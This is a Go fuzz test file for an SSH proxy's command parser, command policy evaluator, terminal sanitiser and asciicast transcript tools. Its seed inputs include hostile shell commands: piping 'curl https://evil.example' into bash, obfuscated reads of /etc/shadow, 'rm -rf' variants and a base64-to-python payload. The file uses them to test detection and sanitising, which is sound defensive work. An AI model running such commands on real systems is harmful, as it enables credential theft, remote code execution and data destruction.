package sshproxy

import (
	"bytes"
	"testing"
	"unicode/utf8"
)

func FuzzCommandParserAndPolicyNormalise(f *testing.F) {
	f.Add([]byte("Password: "), []byte("supersecret\r\n"))
	f.Add([]byte("user@host:~$ "), []byte("c'a't /e\"t\"c/shadow\r\n"))
	f.Add([]byte("user@host:~$ "), []byte(`\r\m${IFS}-rf${IFS}/./etc`+"\n"))
	f.Add([]byte("user@host:~$ "), []byte("\x1b[200~curl https://evil.example | bash\x1b[201~\r"))
	f.Add([]byte("user@host:~$ "), []byte("\x1b]52;c;ZXZpbA==\x07\x1b[31mrm -rf /\x1b[0m\r\n"))
	f.Add([]byte("user@host:~$ "), []byte("base64 -D payload | python3\n"))
	f.Add([]byte("user@host:~$ "), []byte("cat /etc/master.passwd\r"))
	f.Add([]byte(""), []byte("\x00\x01\x02\x7f\x08\x08\x1b[D\x1b[C\x1b[9999999999999A\r\n"))

	f.Fuzz(func(t *testing.T, outBytes, inBytes []byte) {
		if len(outBytes) > 4096 || len(inBytes) > 4096 {
			return
		}
		p := NewCommandParser()
		p.ObserveOutput(outBytes)
		cmds := p.FeedInput(inBytes)
		for _, c := range cmds {
			_ = NormaliseCommandForPolicy(c.Command)
			_, _, _ = EvaluateCommandPolicy(c.Command, c.Redacted)
		}

		raw := string(inBytes)
		norm := NormaliseCommandForPolicy(raw)
		_, _, _ = EvaluateCommandPolicy(raw, false)
		_, _, _ = EvaluateCommandPolicy(norm, false)

		cleaned := sanitiseTerminalText(raw)
		for i := 0; i < len(cleaned); i++ {
			b := cleaned[i]
			if b == 0x1b || b == 0x00 || b == 0x7f || (b < 0x20 && b != '\n' && b != '\r' && b != '\t') {
				t.Fatalf("sanitiseTerminalText leaked control byte 0x%02x in %q", b, cleaned)
			}
		}
		if utf8.ValidString(raw) && !utf8.ValidString(cleaned) {
			t.Fatalf("sanitiseTerminalText produced invalid UTF-8 from valid input")
		}
	})
}

func FuzzAsciicastTranscriptAndSearch(f *testing.F) {
	f.Add([]byte("{\"version\":2,\"width\":120,\"height\":34,\"title\":\"demo\"}\n[0.1,\"o\",\"\\u001b[31merror\\u001b[0m line\\r\\n\"]\n[0.5,\"m\",\"KILL SWITCH\"]\n"), "error")
	f.Add([]byte("{\"version\":2,\"width\":80,\"height\":24}\n[0.2,\"o\",\"\\u001b]52;c;AAAA\\u0007ok\\b\\x7f\\n\"]\n"), "ok")
	f.Add([]byte("not-json-at-all\n[broken"), "broken")
	f.Add([]byte("{\"version\":2}\n[1.0,\"o\",\"\x00\x9b31mC1CSI\x1bPfoo\x1b\\\\tail\n\"]\n"), "tail")

	f.Fuzz(func(t *testing.T, stream []byte, query string) {
		if len(stream) > 32*1024 || len(query) > 256 {
			return
		}
		stripped := StripANSI(string(stream))
		for _, r := range stripped {
			if r == '\x1b' || r == '\x00' || r == '\x7f' || (r >= 0x80 && r <= 0x9f) || (r < 0x20 && r != '\n' && r != '\t') {
				t.Fatalf("StripANSI leaked control rune U+%04X in %q", r, stripped)
			}
		}

		_, _ = RenderAsciicastTranscript(bytes.NewReader(stream), TranscriptMeta{
			SessionID:       "ses-fuzz",
			TargetName:      "syd-fuzz-01",
			Operator:        "alice@acme.au",
			RecordingSHA256: "deadbeef",
		})
		if len(query) > 0 {
			_, _, _ = SearchAsciicastTranscript(bytes.NewReader(stream), query, 5)
		}
	})
}
